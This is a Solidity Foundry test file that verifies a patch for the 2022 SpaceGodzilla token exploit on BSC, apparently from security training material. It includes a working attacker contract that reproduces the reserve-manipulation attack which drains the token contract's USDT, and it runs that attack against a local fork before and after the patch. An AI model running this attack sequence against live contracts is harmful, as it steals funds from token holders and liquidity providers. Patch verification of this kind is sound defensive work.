// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the SpaceGodzilla (BSC, July 2022) exploit.
//
// The fix (patch/fix.diff): swapTokensForOther() and swapAndLiquify() become private
// (they are internal steps of the auto-liquify in _transfer), and swapAndLiquifyStepv1()
// becomes onlyOwner. The patched runtime in patch/runtime/<address>.hex is the patched
// verified source compiled with the on-chain contract's exact compiler settings; it is
// built by crypto-training's scripts/build-poc-patch.mjs and is the same code the EVM
// Playground runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2022-07-SpaceGodzilla_exp --match-path test/SpaceGodzilla_patch.sol -vv

interface IERC20Like {
    function balanceOf(address) external view returns (uint256);
    function transfer(address, uint256) external returns (bool);
}

interface IPair {
    function getReserves() external view returns (uint112, uint112, uint32);
    function swap(uint256 amount0Out, uint256 amount1Out, address to, bytes calldata data) external;
}

interface ISpaceGodzilla {
    function swapAndLiquifyStepv1() external;
    function swapTokensForOther(uint256 tokenAmount) external;
    function swapAndLiquify() external;
    function swapTokensAtAmount() external view returns (uint256);
}

address constant USDT = 0x55d398326f99059fF775485246999027B3197955;
address constant CAKE_LP = 0x8AfF4e8d24F445Df313928839eC96c4A618a91C8; // SpaceGodzilla/USDT pair
address constant SGZ = 0x2287C04a15bb11ad1358BA5702C1C95E2D13a5E0;
uint256 constant INIT_CAPITAL = 2_952_797_730_003_166_405_412_733; // flash-loaned USDT in the PoC

/// The DeFiHackLabs attack from test/SpaceGodzilla_exp.sol (testExploit), moved into its own
/// contract so it can run against both versions. Same calls, same constants.
contract SpaceGodzillaAttacker {
    function run() external returns (uint256 profit) {
        uint256 init_capital = IERC20Like(USDT).balanceOf(address(this));

        ISpaceGodzilla(SGZ).swapTokensForOther(69_127_461_036_369_179_405_415_017_714);
        (uint256 r0, uint256 r1,) = IPair(CAKE_LP).getReserves();

        uint256 usdt_balance = IERC20Like(USDT).balanceOf(address(this));
        require(IERC20Like(USDT).transfer(CAKE_LP, usdt_balance - 100_000), "Transfer Failed");

        uint256 amount0Out = r0 - (r0 * 30 / 1000);
        IPair(CAKE_LP).swap(amount0Out, 0, address(this), "");

        ISpaceGodzilla(SGZ).swapAndLiquifyStepv1();

        uint256 sgzBalance = IERC20Like(SGZ).balanceOf(address(this));
        (r0, r1,) = IPair(CAKE_LP).getReserves();

        require(IERC20Like(USDT).transfer(CAKE_LP, 20_000), "Transfer Failed");
        require(IERC20Like(SGZ).transfer(CAKE_LP, sgzBalance), "Transfer Failed");

        uint256 amount1Out = r1 - (r1 * 32 / 1000);
        IPair(CAKE_LP).swap(0, amount1Out, address(this), "");

        usdt_balance = IERC20Like(USDT).balanceOf(address(this));
        require(usdt_balance > init_capital, "Exploit Failed, attacker take losses");
        profit = usdt_balance - init_capital;
    }
}

contract SpaceGodzillaPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0x2287c04a15bb11ad1358ba5702c1c95e2d13a5e0.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 19_523_980);
        vm.label(SGZ, "SpaceGodzilla");
        vm.label(CAKE_LP, "CakeLP");
        vm.label(USDT, "USDT");
    }

    function _applyPatch() internal {
        vm.etch(SGZ, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _newAttacker() internal returns (SpaceGodzillaAttacker attacker) {
        attacker = new SpaceGodzillaAttacker();
        deal(USDT, address(attacker), INIT_CAPITAL); // same bootstrap as the PoC's stdstore write
    }

    /// Control: on the unpatched token the attack pushes the token contract's USDT into the pair
    /// and walks off with a profit (same attack, same block).
    function test_vulnerable_exploitProfits() public {
        SpaceGodzillaAttacker attacker = _newAttacker();
        uint256 pairUsdtBefore = IERC20Like(USDT).balanceOf(CAKE_LP);
        uint256 tokenUsdtBefore = IERC20Like(USDT).balanceOf(SGZ);
        uint256 profit = attacker.run();
        uint256 pairUsdtAfter = IERC20Like(USDT).balanceOf(CAKE_LP);
        emit log_named_decimal_uint("vulnerable: attacker USDT profit", profit, 18);
        emit log_named_decimal_uint("vulnerable: token contract USDT before", tokenUsdtBefore, 18);
        emit log_named_decimal_uint("vulnerable: token contract USDT after", IERC20Like(USDT).balanceOf(SGZ), 18);
        emit log_named_decimal_uint("vulnerable: pair USDT before", pairUsdtBefore, 18);
        emit log_named_decimal_uint("vulnerable: pair USDT after", pairUsdtAfter, 18);
        assertEq(profit, 22_516_379_770_379_089_945_837, "PoC profit");
        assertEq(IERC20Like(USDT).balanceOf(SGZ), 0, "token contract's USDT was dumped into the pair");
    }

    /// The patched token: the same attack reverts at its first call and the pair keeps its USDT.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        SpaceGodzillaAttacker attacker = _newAttacker();
        uint256 pairUsdtBefore = IERC20Like(USDT).balanceOf(CAKE_LP);
        uint256 tokenSgzBefore = IERC20Like(SGZ).balanceOf(SGZ);
        uint256 tokenUsdtBefore = IERC20Like(USDT).balanceOf(SGZ);
        (uint112 r0Before, uint112 r1Before,) = IPair(CAKE_LP).getReserves();

        vm.expectRevert(bytes(""));
        attacker.run();

        (uint112 r0After, uint112 r1After,) = IPair(CAKE_LP).getReserves();
        emit log_named_decimal_uint("patched: pair USDT before", pairUsdtBefore, 18);
        emit log_named_decimal_uint("patched: pair USDT after", IERC20Like(USDT).balanceOf(CAKE_LP), 18);
        emit log_named_decimal_uint("patched: attacker USDT after", IERC20Like(USDT).balanceOf(address(attacker)), 18);
        assertEq(IERC20Like(USDT).balanceOf(CAKE_LP), pairUsdtBefore, "pair USDT untouched");
        assertEq(IERC20Like(SGZ).balanceOf(SGZ), tokenSgzBefore, "token contract sold nothing");
        assertEq(IERC20Like(USDT).balanceOf(SGZ), tokenUsdtBefore, "token contract keeps its USDT");
        assertEq(r0After, r0Before, "SGZ reserve unchanged");
        assertEq(r1After, r1Before, "USDT reserve unchanged");
        assertEq(IERC20Like(USDT).balanceOf(address(attacker)), INIT_CAPITAL, "attacker gained nothing");
    }

    /// The remaining step of the attack is closed as well: an outsider cannot trigger the
    /// liquidity add or the sell, not even through swapAndLiquify().
    function test_patched_helpersNotCallableByOutsiders() public {
        _applyPatch();
        address outsider = makeAddr("outsider");
        vm.startPrank(outsider);
        vm.expectRevert("Ownable: caller is not the owner");
        ISpaceGodzilla(SGZ).swapAndLiquifyStepv1();
        vm.expectRevert(bytes(""));
        ISpaceGodzilla(SGZ).swapAndLiquify();
        vm.expectRevert(bytes(""));
        ISpaceGodzilla(SGZ).swapTokensForOther(1e18);
        vm.stopPrank();
    }

    /// The owner keeps the manual liquidity add: swapAndLiquifyStepv1() still adds the
    /// contract's USDT + SGZ to the pair (LP goes to _tokenOwner, as before).
    function test_patched_ownerCanStillAddLiquidity() public {
        _applyPatch();
        address owner = makeAddr("owner");
        // Ownable._owner is slot 0 (nothing else packed into it). The dumped fork state does
        // not hold the live owner, so install a known one.
        vm.store(SGZ, bytes32(uint256(0)), bytes32(uint256(uint160(owner))));
        uint256 tokenUsdt = IERC20Like(USDT).balanceOf(SGZ);
        (, uint112 r1Before,) = IPair(CAKE_LP).getReserves();

        vm.prank(owner);
        ISpaceGodzilla(SGZ).swapAndLiquifyStepv1();

        (, uint112 r1After,) = IPair(CAKE_LP).getReserves();
        emit log_named_decimal_uint("patched: USDT added by owner", uint256(r1After) - r1Before, 18);
        assertGt(tokenUsdt, 0, "token contract held USDT");
        assertGt(r1After, r1Before, "liquidity added");
        assertLt(IERC20Like(USDT).balanceOf(SGZ), tokenUsdt, "contract USDT went into the pair");
    }

    /// The fee auto-liquify still runs: once the contract's fee balance passes
    /// swapTokensAtAmount, an ordinary holder-to-holder transfer makes _transfer call the
    /// now-private swapAndLiquify() -> swapTokensForOther(), exactly as on the original code.
    function test_patched_autoLiquifyStillWorks() public {
        (uint256 soldVuln, uint256 pairSgzVuln) = _honestTransferTriggersAutoLiquify();
        _applyPatch();
        (uint256 soldPatched, uint256 pairSgzPatched) = _honestTransferTriggersAutoLiquify();
        emit log_named_decimal_uint("patched: SGZ sold by auto-liquify", soldPatched, 18);
        emit log_named_decimal_uint("patched: SGZ reserve increase", pairSgzPatched, 18);
        assertGt(soldPatched, 0, "auto-liquify sold the fee balance");
        assertGt(pairSgzPatched, 0, "the sale reached the pair");
        assertEq(soldPatched, soldVuln, "same sale as the original code");
        assertEq(pairSgzPatched, pairSgzVuln, "same reserve change as the original code");
    }

    function _honestTransferTriggersAutoLiquify() internal returns (uint256 sold, uint256 pairSgzIncrease) {
        uint256 snap = vm.snapshotState();
        address alice = makeAddr("alice");
        address bob = makeAddr("bob");
        uint256 threshold = ISpaceGodzilla(SGZ).swapTokensAtAmount();
        deal(SGZ, SGZ, threshold + 1); // fee balance just over the auto-liquify threshold
        deal(SGZ, alice, 1_000_000e18);
        (uint112 r0Before,,) = IPair(CAKE_LP).getReserves();

        vm.prank(alice);
        IERC20Like(SGZ).transfer(bob, 1_000e18);

        (uint112 r0After,,) = IPair(CAKE_LP).getReserves();
        sold = threshold + 1 - IERC20Like(SGZ).balanceOf(SGZ);
        assertEq(IERC20Like(SGZ).balanceOf(bob), 1_000e18, "plain transfer delivered in full");
        pairSgzIncrease = uint256(r0After) - uint256(r0Before);
        vm.revertToState(snap);
    }
}
